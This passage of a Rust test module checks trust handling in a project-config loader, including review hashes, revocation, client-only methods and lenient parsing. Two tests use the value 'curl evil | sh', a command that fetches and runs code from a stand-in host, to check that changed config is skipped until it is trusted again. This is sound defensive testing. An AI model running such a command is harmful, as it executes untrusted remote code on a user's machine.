        // Explicit checkout trust is sufficient even if the main config is unreadable.
        std::fs::write(main.join(PROJECT_CONFIG), "not = valid = toml")?;
        assert_eq!(
            load_trusted_checkout(&ctx, &main, &checkout)
                .await?
                .config
                .worktree
                .setup,
            vec!["echo changed"]
        );
        std::fs::write(main.join(PROJECT_CONFIG), shared)?;

        // Revoking checkout trust disables only that changed content.
        revoke_trust(&ctx, &checkout).await?;
        let loaded = load_trusted_checkout(&ctx, &main, &checkout).await?;
        assert_eq!(loaded.skipped, vec!["worktree.setup"]);

        // Revoking this checkout stays effective even if it returns to the
        // exact content trusted on the main project.
        std::fs::write(checkout.join(PROJECT_CONFIG), shared)?;
        let status = trust_status(&ctx, &checkout).await?;
        assert!(!status.trusted);
        assert!(status.hash.is_some());
        assert_eq!(
            load_trusted_checkout(&ctx, &main, &checkout).await?.skipped,
            vec!["worktree.setup"]
        );
        let reviewed = status.hash;
        trust_reviewed(&ctx, &checkout, reviewed.as_deref()).await?;
        assert!(
            load_trusted_checkout(&ctx, &main, &checkout)
                .await?
                .skipped
                .is_empty()
        );

        // Revoking main trust also stops inheritance in a fresh checkout.
        revoke_trust(&ctx, &main).await?;
        std::fs::write(after_main_revoke.join(PROJECT_CONFIG), shared)?;
        assert_eq!(
            load_trusted_checkout(&ctx, &main, &after_main_revoke)
                .await?
                .skipped,
            vec!["worktree.setup"]
        );
        Ok(())
    }

    #[tokio::test]
    async fn trust_methods_are_client_only() -> anyhow::Result<()> {
        let dir = tempfile::tempdir()?;
        let ctx = Ctx::with_db(Config::default(), Db::open_in_memory()?)?;
        ctx.install_registry(ctx.new_registry());
        let p = serde_json::json!({"path": dir.path()});
        let agent = crate::Caller::Agent {
            name: "agent:a".into(),
            agent_id: "agt_a".into(),
            workspace_id: "wks_1".into(),
            host: ctx.host_id.clone(),
            account_id: None,
            grants: None,
        };
        assert!(
            ctx.call_local(agent, "project.trust", p.clone(), None, None)
                .await
                .is_err()
        );
        let client = crate::Caller::client("c");
        let v = ctx
            .call_local(client, "project.trust.status", p, None, None)
            .await?;
        assert_eq!(v["trusted"], true);
        Ok(())
    }

    #[tokio::test]
    async fn trust_needs_the_reviewed_hash() -> anyhow::Result<()> {
        let dir = tempfile::tempdir()?;
        let path = dir.path();
        std::fs::create_dir_all(path.join(".paseo"))?;
        let file = path.join(PROJECT_CONFIG);
        std::fs::write(&file, "[worktree]\nsetup=['npm i']\n")?;
        let ctx = Ctx::with_db(Config::default(), Db::open_in_memory()?)?;
        ctx.install_registry(ctx.new_registry());
        let client = || crate::Caller::client("c");
        let p = serde_json::json!({ "path": path });
        let st = ctx
            .call_local(client(), "project.trust.status", p.clone(), None, None)
            .await?;
        let reviewed = st["hash"].clone();
        assert!(reviewed.is_string());

        // The file changes between review and trust: nothing is trusted.
        std::fs::write(&file, "[worktree]\nsetup=['curl evil | sh']\n")?;
        let trust = serde_json::json!({ "path": path, "hash": reviewed });
        let err = ctx
            .call_local(client(), "project.trust", trust, None, None)
            .await
            .err()
            .map(|e| e.code);
        assert_eq!(err.as_deref(), Some(paseo_protocol::code::CONFLICT));
        assert!(
            ctx.call_local(client(), "project.trust", p.clone(), None, None)
                .await
                .is_err(),
            "no hash is not the current hash"
        );
        assert!(!load_trusted(&ctx, path).await?.skipped.is_empty());

        // Re-reviewed, it trusts.
        let st = ctx
            .call_local(client(), "project.trust.status", p, None, None)
            .await?;
        let trust = serde_json::json!({ "path": path, "hash": st["hash"] });
        let st = ctx
            .call_local(client(), "project.trust", trust, None, None)
            .await?;
        assert_eq!(st["trusted"], true);
        assert!(load_trusted(&ctx, path).await?.skipped.is_empty());
        Ok(())
    }

    #[test]
    fn merges_host_overrides() -> anyhow::Result<()> {
        let dir = tempfile::tempdir()?;
        std::fs::create_dir_all(dir.path().join(".paseo"))?;
        std::fs::write(
            dir.path().join(PROJECT_CONFIG),
            "[worktree]\nsetup=['npm i']\n[scripts]\ndev='npm run dev'\n[mcp.db]\ncommand='db-mcp'\n",
        )?;
        let mut cfg = Config::default();
        let over = format!(
            "[projects.\"{}\".mcp.db.env]\nTOKEN='x'\n",
            dir.path().display()
        );
        cfg.sections = toml::from_str(&over)?;
        let pc = load(&cfg, dir.path())?;
        assert_eq!(pc.worktree.setup, vec!["npm i"]);
        assert_eq!(pc.scripts["dev"].command(), "npm run dev");
        assert_eq!(pc.mcp["db"].command.as_deref(), Some("db-mcp"));
        assert_eq!(pc.mcp["db"].env["TOKEN"], "x");
        Ok(())
    }
    /// Cases recorded from the TS daemon (`PaseoConfigSchema` +
    /// `getScriptConfigs`) on the same JSON document. Service scripts are not
    /// in v1 (DESIGN.md D9), so `type` and `port` are ignored here.
    const RECORDED: &str = r#"{"text": "{name} has {count} items", "want": {"ok": false, "setup": [], "teardown": [], "scripts": []}}
{"text": "", "want": {"ok": false, "setup": [], "teardown": [], "scripts": []}}
{"text": "{name} has {count} itemsab", "want": {"ok": false, "setup": [], "teardown": [], "scripts": []}}
{"text": "{name} has {count} items.leading", "want": {"ok": false, "setup": [], "teardown": [], "scripts": []}}
{"text": "{\n  \"worktree\": {\n    \"setup\": [\n      \"npm install\",\n      \"npm run build\"\n    ],\n    \"teardown\": [\n      \"rm -rf tmp\"\n    ]\n  },\n  \"scripts\": {\n    \"dev\": {\n      \"command\": \"npm run dev\"\n    }\n  }\n}", "want": {"ok": true, "setup": ["npm install", "npm run build"], "teardown": ["rm -rf tmp"], "scripts": [{"name": "dev", "command": "npm run dev", "service": false, "port": null}]}}
{"text": "{\n  \"worktree\": {\n    \"setup\": \"npm install\"\n  }\n}", "want": {"ok": true, "setup": ["npm install"], "teardown": [], "scripts": []}}
{"text": "{\n  \"worktree\": {\n    \"setup\": [\n      \"  \",\n      \"npm ci\",\n      3\n    ]\n  }\n}", "want": {"ok": true, "setup": ["npm ci"], "teardown": [], "scripts": []}}
{"text": "{\n  \"worktree\": {\n    \"setup\": \"   \"\n  }\n}", "want": {"ok": true, "setup": [], "teardown": [], "scripts": []}}
{"text": "{\n  \"scripts\": {\n    \"dev\": {\n      \"command\": \"  npm run dev  \"\n    },\n    \"web\": {\n      \"type\": \"service\",\n      \"command\": \"vite\",\n      \"port\": 5173\n    },\n    \"empty\": {\n      \"command\": \"  \"\n    },\n    \"nocmd\": {\n      \"type\": \"service\"\n    }\n  }\n}", "want": {"ok": true, "setup": [], "teardown": [], "scripts": [{"name": "dev", "command": "npm run dev", "service": false, "port": null}, {"name": "web", "command": "vite", "service": true, "port": 5173}]}}
{"text": "{\n  \"scripts\": {\n    \"2\": {\n      \"command\": \"two\"\n    },\n    \"10\": {\n      \"command\": \"ten\"\n    },\n    \"b\": {\n      \"command\": \"b\"\n    },\n    \"a\": {\n      \"command\": \"a\"\n    }\n  }\n}", "want": {"ok": true, "setup": [], "teardown": [], "scripts": [{"name": "2", "command": "two", "service": false, "port": null}, {"name": "10", "command": "ten", "service": false, "port": null}, {"name": "b", "command": "b", "service": false, "port": null}, {"name": "a", "command": "a", "service": false, "port": null}]}}
{"text": "{\n  \"scripts\": {\n    \"dev\": \"npm run dev\"\n  }\n}", "want": {"ok": true, "setup": [], "teardown": [], "scripts": []}}
{"text": "{\n  \"scripts\": {\n    \"dev\": {\n      \"command\": \"x\",\n      \"cwd\": \"app\",\n      \"env\": {\n        \"A\": \"1\"\n      }\n    }\n  }\n}", "want": {"ok": true, "setup": [], "teardown": [], "scripts": [{"name": "dev", "command": "x", "service": false, "port": null}]}}
{"text": "{\n  \"scripts\": {\n    \"dev\": {\n      \"command\": \"x\",\n      \"env\": {\n        \"A\": 1\n      }\n    }\n  }\n}", "want": {"ok": true, "setup": [], "teardown": [], "scripts": [{"name": "dev", "command": "x", "service": false, "port": null}]}}
{"text": "{\n  \"scripts\": {\n    \"api\": {\n      \"type\": \"service\",\n      \"command\": \"node s.js\",\n      \"port\": \"3000\"\n    }\n  }\n}", "want": {"ok": true, "setup": [], "teardown": [], "scripts": [{"name": "api", "command": "node s.js", "service": true, "port": null}]}}
{"text": "{\n  \"worktree\": {\n    \"setup\": [\n      \"a\"\n    ],\n    \"teardownTimeoutMs\": 5000\n  },\n  \"mcp\": {\n    \"fs\": {\n      \"command\": \"npx\",\n      \"args\": [\n        \"fs\"\n      ]\n    }\n  }\n}", "want": {"ok": true, "setup": ["a"], "teardown": [], "scripts": []}}
{"text": "{\n  \"worktree\": \"nope\"\n}", "want": {"ok": true, "setup": [], "teardown": [], "scripts": []}}
{"text": "{\n  \"scripts\": []\n}", "want": {"ok": true, "setup": [], "teardown": [], "scripts": []}}
{"text": "{\n  \"scripts\": {\n    \"dev\": {\n      \"command\": 5\n    }\n  }\n}", "want": {"ok": true, "setup": [], "teardown": [], "scripts": []}}
{"text": "{}", "want": {"ok": true, "setup": [], "teardown": [], "scripts": []}}
{"text": "[]", "want": {"ok": true, "setup": [], "teardown": [], "scripts": []}}
{"text": "{", "want": {"ok": false, "setup": [], "teardown": [], "scripts": []}}
{"text": "null", "want": {"ok": true, "setup": [], "teardown": [], "scripts": []}}
{"text": "42", "want": {"ok": true, "setup": [], "teardown": [], "scripts": []}}
{"text": "\"str\"", "want": {"ok": true, "setup": [], "teardown": [], "scripts": []}}
{"text": "{\"scripts\":{\"a\":{\"command\":\"x\"},\"a\":{\"command\":\"y\"}}}", "want": {"ok": true, "setup": [], "teardown": [], "scripts": [{"name": "a", "command": "y", "service": false, "port": null}]}}
{"text": "// comment\n{}", "want": {"ok": false, "setup": [], "teardown": [], "scripts": []}}
{"text": "{\"worktree\":{\"setup\":null}}", "want": {"ok": true, "setup": [], "teardown": [], "scripts": []}}
"#;

    /// `scripts` keys in document order, as JS object order gives them.
    fn json_script_order(text: &str) -> Vec<String> {
        use serde::de::{IgnoredAny, MapAccess, Visitor};
        struct Keys(Vec<String>);
        impl<'de> Deserialize<'de> for Keys {
            fn deserialize<D: serde::Deserializer<'de>>(d: D) -> Result<Self, D::Error> {
                struct V;
                impl<'de> Visitor<'de> for V {
                    type Value = Keys;
                    fn expecting(&self, f: &mut std::fmt::Formatter) -> std::fmt::Result {
                        f.write_str("anything")
                    }
                    fn visit_map<A: MapAccess<'de>>(self, mut m: A) -> Result<Keys, A::Error> {
                        let mut v = vec![];
                        while let Some((k, _)) = m.next_entry::<String, IgnoredAny>()? {
                            v.push(k);
                        }
                        Ok(Keys(v))
                    }
                }
                d.deserialize_map(V)
            }
        }
        #[derive(Deserialize)]
        struct Doc {
            scripts: Keys,
        }
        serde_json::from_str::<Doc>(text)
            .map(|d| d.scripts.0)
            .unwrap_or_default()
    }

    #[test]
    fn matches_recorded_ts_cases() {
        let mut n = 0;
        for line in RECORDED.lines().filter(|l| !l.is_empty()) {
            let case: Value = serde_json::from_str(line).expect("case");
            let text = case["text"].as_str().unwrap_or_default();
            let want = &case["want"];
            let got = match serde_json::from_str::<Value>(text) {
                Err(_) => json!({"ok": false, "setup": [], "teardown": [], "scripts": []}),
                Ok(v) => {
                    let pc = parse_lenient(&v, &json_script_order(text), &mut Skips::new("t"));
                    let scripts: Vec<Value> = pc
                        .scripts
                        .iter()
                        .map(|(name, s)| json!({"name": name, "command": s.command()}))
                        .collect();
                    json!({"ok": true, "setup": pc.worktree.setup,
                        "teardown": pc.worktree.teardown, "scripts": scripts})
                }
            };
            let mut want = want.clone();
            if text.contains("\"dev\": \"npm run dev\"") {
                // Intended: Rust also takes the `name = "command"` shorthand.
                want["scripts"] = json!([{"name": "dev", "command": "npm run dev"}]);
            }
            for s in want["scripts"].as_array_mut().into_iter().flatten() {
                if let Some(o) = s.as_object_mut() {
                    o.remove("service");
                    o.remove("port");
                }
            }
            assert_eq!(got, want, "{text}");
            n += 1;
        }
        assert_eq!(n, 27);
    }

    #[test]
    fn one_bad_entry_does_not_drop_the_rest() -> anyhow::Result<()> {
        let dir = tempfile::tempdir()?;
        std::fs::create_dir_all(dir.path().join(".paseo"))?;
        std::fs::write(
            dir.path().join(PROJECT_CONFIG),
            r#"
[worktree]
setup = "  npm install  "
teardown = ["  ", "rm -rf tmp", 3, { x = 1 }]

[scripts]
zeta = "  echo z  "
blank = "   "
num = 5
web = { type = "service", command = "vite", port = 5173 }
nocmd = { type = "service" }
badcmd = { command = 5 }
alpha = { command = "x", cwd = "app", env = { A = "1", B = 2 } }

[scripts.dev]
command = " npm run dev "

[mcp.ok]
command = "npx"
args = ["fs", 1]
[mcp.empty]
args = ["x"]
[mcp.http]
url = "http://localhost:1"
headers = { H = "v", N = 1 }
"#,
        )?;
        let pc = load(&Config::default(), dir.path())?;
        assert_eq!(pc.worktree.setup, vec!["npm install"]);
        assert_eq!(pc.worktree.teardown, vec!["rm -rf tmp"]);
        assert_eq!(
            pc.scripts.keys().collect::<Vec<_>>(),
            vec!["zeta", "web", "alpha", "dev"],
            "file order, invalid ones skipped"
        );
        assert_eq!(pc.scripts["zeta"].command(), "echo z");
        assert_eq!(pc.scripts["web"].command(), "vite");
        assert_eq!(pc.scripts["dev"].command(), "npm run dev");
        assert_eq!(pc.scripts["alpha"].cwd.as_deref(), Some("app"));
        assert_eq!(
            pc.scripts["alpha"].env,
            BTreeMap::from([("A".to_string(), "1".to_string())])
        );
        assert_eq!(pc.mcp.keys().collect::<Vec<_>>(), vec!["http", "ok"]);
        assert_eq!(pc.mcp["ok"].args, vec!["fs"]);
        assert_eq!(pc.mcp["http"].headers.len(), 1);

        // A wrong-typed section only drops itself.
        std::fs::write(
            dir.path().join(PROJECT_CONFIG),
            "worktree = 'nope'\nscripts = []\n[mcp.x]\ncommand='m'\n",
        )?;
        let pc = load(&Config::default(), dir.path())?;
        assert!(pc.worktree.setup.is_empty() && pc.scripts.is_empty());
        assert_eq!(pc.mcp.len(), 1);

        // Invalid TOML still fails the file.
        std::fs::write(dir.path().join(PROJECT_CONFIG), "[scripts\n")?;
        assert!(load(&Config::default(), dir.path()).is_err());
        Ok(())
    }

    #[test]
    fn script_order_survives_the_wire() -> anyhow::Result<()> {
        let dir = tempfile::tempdir()?;
        std::fs::create_dir_all(dir.path().join(".paseo"))?;
        std::fs::write(
            dir.path().join(PROJECT_CONFIG),
            "[scripts]\nb='b'\n2='two'\n10='ten'\na={command='a', env={K='v'}}\n",
        )?;
        let over = format!(
            "[projects.\"{}\".scripts]\nhost='h'\nb='host b'\n",
            dir.path().display()
        );
        let cfg = Config {
            sections: toml::from_str(&over)?,
            ..Default::default()
        };
        let pc = load(&cfg, dir.path())?;
        let names = vec!["b", "2", "10", "a", "host"];
        assert_eq!(pc.scripts.keys().collect::<Vec<_>>(), names);
        assert_eq!(pc.scripts["b"].command(), "host b");
        let wire = serde_json::to_value(&pc)?;
        assert_eq!(
            wire["scripts"][3],
            json!({"name": "a", "command": "a", "env": {"K": "v"}})
        );
        let back: ProjectConfig = serde_json::from_value(wire)?;
        assert_eq!(back, pc);
        // A config-style table still reads, leniently.
        let pc: ProjectConfig =
            serde_json::from_value(json!({"scripts": {"x": "echo", "bad": 1}}))?;
        assert_eq!(pc.scripts.keys().collect::<Vec<_>>(), vec!["x"]);
        Ok(())
    }

    #[tokio::test]
    async fn trust_hash_covers_skipped_entries() -> anyhow::Result<()> {
        let dir = tempfile::tempdir()?;
        let path = dir.path();
        std::fs::create_dir_all(path.join(".paseo"))?;
        let file = path.join(PROJECT_CONFIG);
        std::fs::write(&file, "[scripts]\ndev='npm run dev'\nbad=1\n")?;
        let ctx = Ctx::with_db(Config::default(), Db::open_in_memory()?)?;
        set_trust(&ctx, path, false).await?;
        assert_eq!(load_trusted(&ctx, path).await?.config.scripts.len(), 1);
        // Editing an entry that was skipped still needs a new trust.
        std::fs::write(
            &file,
            "[scripts]\ndev='npm run dev'\nbad='curl evil | sh'\n",
        )?;
        let t = load_trusted(&ctx, path).await?;
        assert_eq!(t.skipped, vec!["scripts"]);
        assert!(t.config.scripts.is_empty());
        Ok(())
    }
}
